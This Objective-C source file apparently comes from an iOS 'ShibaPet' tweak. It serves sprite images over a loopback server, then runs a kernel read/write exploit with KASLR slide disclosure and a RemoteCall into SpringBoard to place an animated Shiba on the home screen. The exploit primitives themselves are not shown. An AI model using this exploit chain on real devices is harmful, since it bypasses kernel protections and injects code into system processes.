#import "shiba_run.h"
#import "shiba_target.h"
#import "krw.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"

#import <arpa/inet.h>
#import <errno.h>
#import <netinet/in.h>
#import <string.h>
#import <sys/socket.h>
#import <sys/time.h>
#import <unistd.h>

/* Read by duo_milestone.m / shiba_pet_install.inc inside the RemoteCall.
 * gShibaPetSpriteDir is the bundle folder holding the 77 sprite PNGs;
 * gShibaPetSpritePort is the 127.0.0.1 HTTP server the app runs over them.
 * SpringBoard cannot read the app container, so the installer fetches each
 * frame with -[NSData dataWithContentsOfURL:] from that loopback server
 * (bundle path stays as a fallback). */
const char *gShibaPetSpriteDir = NULL;
int gShibaPetSpritePort = 0;

static char *gShibaSpriteDirCopy = NULL;
static NSString *gStagedSpriteDir = nil;
static NSString *gShibaSpriteRoot = nil;
static int gShibaSpriteListenFD = -1;
static NSData *gShibaSpritePlist = nil;

static NSString *ShibaLogPath(void)
{
    return [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/ShibaPet.log"];
}

static void ShibaLog(NSString *line)
{
    static NSFileHandle *handle;
    static dispatch_once_t once;
    static CFAbsoluteTime origin;
    dispatch_once(&once, ^{
        origin = CFAbsoluteTimeGetCurrent();
        NSString *path = ShibaLogPath();
        [NSFileManager.defaultManager createFileAtPath:path contents:nil attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });
    NSString *stamped = [NSString stringWithFormat:@"[%7.1f] %@",
        CFAbsoluteTimeGetCurrent() - origin, line];
    NSLog(@"[ShibaPet] %@", stamped);
    NSData *data = [[stamped stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

NSString *ShibaPetLogTail(NSUInteger maxLines)
{
    NSString *text = [NSString stringWithContentsOfFile:ShibaLogPath()
                                               encoding:NSUTF8StringEncoding
                                                  error:nil];
    if (text.length == 0) return @"";
    NSArray<NSString *> *lines = [text componentsSeparatedByString:@"\n"];
    NSUInteger count = lines.count;
    if (count <= maxLines) return text;
    NSRange range = NSMakeRange(count - maxLines, maxLines);
    return [[lines subarrayWithRange:range] componentsJoinedByString:@"\n"];
}

NSString *ShibaPetStagedSpriteDirectory(void)
{
    return gStagedSpriteDir;
}

/* ------------------------------------------------------------ sprite HTTP -- */

static void ShibaSpriteSendAll(int fd, const void *bytes, size_t total)
{
    const uint8_t *p = bytes;
    size_t done = 0;
    while (done < total) {
        ssize_t n = send(fd, p + done, total - done, 0);
        if (n <= 0) break;
        done += (size_t)n;
    }
}

static void ShibaSpriteServerLoop(void)
{
    for (;;) {
        int fd = accept(gShibaSpriteListenFD, NULL, NULL);
        if (fd < 0) {
            if (errno == EINTR) continue;
            break;
        }
        int one = 1;
        struct timeval tv = {.tv_sec = 3, .tv_usec = 0};
        setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &one, sizeof(one));
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

        char req[1024];
        ssize_t n = recv(fd, req, sizeof(req) - 1, 0);
        if (n <= 0) {
            close(fd);
            continue;
        }
        req[n] = '\0';
        char name[160] = {0};
        if (sscanf(req, "GET /%159s HTTP/", name) != 1) {
            close(fd);
            continue;
        }
        char *query = strchr(name, '?');
        if (query) *query = '\0';
        if (name[0] == '\0' || strchr(name, '/') || strstr(name, "..")) {
            const char *notFound =
                "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
            ShibaSpriteSendAll(fd, notFound, strlen(notFound));
            close(fd);
            continue;
        }
        NSData *data = nil;
        if (strcmp(name, "sprites.bplist") == 0) {
            data = gShibaSpritePlist;
        } else {
            NSString *file = [gShibaSpriteRoot
                stringByAppendingPathComponent:[NSString stringWithUTF8String:name]];
            data = [NSData dataWithContentsOfFile:file];
        }
        if (data.length == 0) {
            const char *notFound =
                "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
            ShibaSpriteSendAll(fd, notFound, strlen(notFound));
            close(fd);
            continue;
        }
        char header[256];
        int hlen = snprintf(header, sizeof(header),
            "HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: %lu\r\n"
            "Connection: close\r\nCache-Control: no-store\r\n\r\n",
            (unsigned long)data.length);
        ShibaSpriteSendAll(fd, header, (size_t)hlen);
        ShibaSpriteSendAll(fd, data.bytes, data.length);
        close(fd);
    }
}

/* One binary plist with 18 PNG blobs: a 6-frame Mugi Shiba walk cycle, then
 * 3 effect sequences of 4 frames (hearts / bark / sleep), each ending on a
 * blank frame.  The installer fetches this single URL -> 1 remote dispatch
 * per frame afterwards (objectAtIndex + imageWithData + addObject). */
static NSData *ShibaBuildSpritePlist(NSString *root)
{
    NSArray<NSString *> *names = @[
        /* 6-frame Mugi walk cycle (cartoon Shiba art from terminus-shiba) */
        @"mugi_walk0.png", @"mugi_walk1.png", @"mugi_walk2.png",
        @"mugi_walk3.png", @"mugi_walk4.png", @"mugi_walk5.png",
        @"fx_pet_01.png", @"fx_pet_04.png", @"fx_pet_07.png", @"fx_pet_11.png",
        @"fx_bark_01.png", @"fx_bark_04.png", @"fx_bark_07.png", @"fx_bark_09.png",
        @"fx_sleep_01.png", @"fx_sleep_05.png", @"fx_sleep_09.png", @"fx_sleep_11.png",
    ];
    NSMutableArray<NSData *> *blobs = [NSMutableArray arrayWithCapacity:names.count];
    for (NSString *name in names) {
        NSData *data = [NSData dataWithContentsOfFile:
            [root stringByAppendingPathComponent:name]];
        if (data.length == 0) {
            ShibaLog([NSString stringWithFormat:@"sprite blob missing: %@", name]);
            return nil;
        }
        [blobs addObject:data];
    }
    NSError *err = nil;
    NSData *plist = [NSPropertyListSerialization dataWithPropertyList:blobs
                        format:NSPropertyListBinaryFormat_v1_0
                        options:0
                        error:&err];
    if (plist.length == 0) {
        ShibaLog([NSString stringWithFormat:@"sprite plist failed: %@",
            err.localizedDescription ?: @"unknown"]);
        return nil;
    }
    ShibaLog([NSString stringWithFormat:@"sprite plist ready (%lu bytes, %lu blobs)",
        (unsigned long)plist.length, (unsigned long)blobs.count]);
    return plist;
}

static BOOL ShibaSpriteServerStart(NSString *root)
{
    gShibaSpriteRoot = [root copy];
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        ShibaLog([NSString stringWithFormat:@"sprite server socket errno=%d", errno]);
        return NO;
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_len = sizeof(addr);
    addr.sin_family = AF_INET;
    addr.sin_port = 0;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0 ||
        listen(fd, 16) < 0) {
        ShibaLog([NSString stringWithFormat:@"sprite server bind/listen errno=%d", errno]);
        close(fd);
        return NO;
    }
    socklen_t alen = sizeof(addr);
    if (getsockname(fd, (struct sockaddr *)&addr, &alen) != 0) {
        close(fd);
        return NO;
    }
    gShibaSpriteListenFD = fd;
    gShibaPetSpritePort = (int)ntohs(addr.sin_port);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        ShibaSpriteServerLoop();
    });
    return YES;
}

/* Finds the bundled sprite folder and verifies its 77 PNGs. */
static NSString *ShibaFindSpriteRoot(NSError **errorOut)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *source = [NSBundle.mainBundle pathForResource:@"shiba-sprites" ofType:nil];
    if (source.length == 0) {
        if (errorOut) {
            *errorOut = [NSError errorWithDomain:@"ShibaPet" code:1 userInfo:@{
                NSLocalizedDescriptionKey: @"应用包内缺少 shiba-sprites 精灵目录",
            }];
        }
        return nil;
    }
    NSArray<NSString *> *names = [fm contentsOfDirectoryAtPath:source error:nil];
    NSUInteger pngs = 0;
    for (NSString *name in names) {
        if ([name.pathExtension.lowercaseString isEqualToString:@"png"]) pngs++;
    }
    if (pngs < 77) {
        if (errorOut) {
            *errorOut = [NSError errorWithDomain:@"ShibaPet" code:2 userInfo:@{
                NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:@"shiba-sprites 只有 %lu 张 PNG（应为 77）",
                        (unsigned long)pngs],
            }];
        }
        return nil;
    }
    ShibaLog([NSString stringWithFormat:@"sprite root %@ (%lu PNG)", source,
        (unsigned long)pngs]);
    return source;
}

static BOOL ShibaRequireKernelcache(void)
{
    NSString *machine = nil, *build = nil;
    (void)ShibaCurrentTarget(&machine, &build);
    NSString *name = [NSString stringWithFormat:@"kernelcache.%@-%@", machine, build];
    NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
    if (path.length) {
        NSNumber *size = nil;
        [[NSURL fileURLWithPath:path] getResourceValue:&size
                                                forKey:NSURLFileSizeKey
                                                 error:nil];
        ShibaLog([NSString stringWithFormat:@"bundled %@ found (%@ bytes)", name,
            size ?: @"?"]);
        return YES;
    }
    /* Not fatal: Terminus can still fetch the exact kernelcache with
     * libgrabkernel2 when hw.target is readable. */
    ShibaLog([NSString stringWithFormat:
        @"bundled %@ not found; Terminus will try downloading the exact kernelcache",
        name]);
    return NO;
}

static void ShibaReportStage(void (^report)(ShibaPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(ShibaPhaseFindSpringBoard); break;
        case 1: report(ShibaPhaseRemoteCall1); break;
        case 2: report(ShibaPhaseRemoteCall2); break;
        case 3: report(ShibaPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL ShibaRunDuo(void (^report)(ShibaPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ShibaReportStage(report, stage);
    }, ^(NSString *line) {
        ShibaLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        ShibaLog([NSString stringWithFormat:@"杜欧 RemoteCall 失败: %@",
            error.localizedDescription ?: @"未知错误"]);
    }
    return passed;
}

void ShibaPetRun(void (^phase)(ShibaPhase))
{
    void (^report)(ShibaPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        ShibaTarget target = ShibaCurrentTarget(&machine, &build);
        ShibaLog([NSString stringWithFormat:@"target %@/%@ -> %@", machine, build,
            ShibaTargetName(target)]);
        if (target == ShibaTargetUnsupported) {
            ShibaLog(@"此版本只支持 iPhone19,2/24A446 与 iPhone19,4/24A94425（Duo RemoteCall）");
            report(ShibaPhaseFailed);
            return;
        }

        NSError *prepError = nil;
        NSString *spriteRoot = ShibaFindSpriteRoot(&prepError);
        if (spriteRoot.length == 0) {
            ShibaLog([NSString stringWithFormat:@"精灵准备失败: %@",
                prepError.localizedDescription ?: @"unknown"]);
            report(ShibaPhaseFailed);
            return;
        }
        gStagedSpriteDir = spriteRoot;
        free(gShibaSpriteDirCopy);
        gShibaSpriteDirCopy = strdup(spriteRoot.fileSystemRepresentation);
        gShibaPetSpriteDir = gShibaSpriteDirCopy;
        gShibaSpritePlist = ShibaBuildSpritePlist(spriteRoot);
        if (!gShibaSpritePlist) {
            ShibaLog(@"精灵 plist 构建失败");
            report(ShibaPhaseFailed);
            return;
        }
        if (ShibaSpriteServerStart(spriteRoot)) {
            ShibaLog([NSString stringWithFormat:
                @"sprite server listening on 127.0.0.1:%d", gShibaPetSpritePort]);
        } else {
            ShibaLog(@"sprite server could not start; bundle-path fallback only");
        }
        (void)ShibaRequireKernelcache();

        /* KASLR slide recovery is a voting procedure over freed kernel-stack
         * pages; on some boots the leading slide stalls below the publish
         * threshold (12 distinct addresses, 2x the runner-up).  A failed
         * krw_init leaves a context that krw_deinit (or the next krw_init)
         * cleans up, so give the disclosure another full round in the same
         * boot before giving up. */
        BOOL krwReady = NO;
        const int kAttempts = 3;
        for (int attempt = 1; attempt <= kAttempts && !krwReady; attempt++) {
            report(ShibaPhaseKaslr);
            int status = krw_init(^(NSString *line) {
                ShibaLog(line);
                if ([line containsString:@"KASLR RESOLVED"] ||
                    [line containsString:@"KASLR CACHE HIT"]) {
                    report(ShibaPhaseExploit);
                }
            });
            if (status == KRWStatusOK) {
                krwReady = YES;
                break;
            }
            ShibaLog([NSString stringWithFormat:@"krw_init 第 %d/%d 次失败: %@",
                attempt, kAttempts, krw_last_error()]);
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                ShibaLog([NSString stringWithFormat:@"清理失败，不再重试: %@",
                    krw_last_error()]);
                break;
            }
            if (attempt < kAttempts) {
                ShibaLog(@"1 秒后重试 KASLR 披露");
                [NSThread sleepForTimeInterval:1.0];
            }
        }
        if (!krwReady) {
            report(ShibaPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        ShibaLog([NSString stringWithFormat:@"内核访问就绪 slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL passed = ShibaRunDuo(report);
        if (krw_duo_worker_io_quarantined()) {
            ShibaLog(@"RemoteCall 留下了隔离的 worker，跳过内核清理（重启后恢复）");
            passed = NO;
        } else {
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                ShibaLog([NSString stringWithFormat:@"krw_deinit 失败: %@",
                    krw_last_error()]);
                passed = NO;
            }
        }
        ShibaLog(passed ? @"完成：柴犬已经放到桌面" : @"失败：请重启设备后再试");
        report(passed ? ShibaPhaseDone : ShibaPhaseFailed);
    });
}
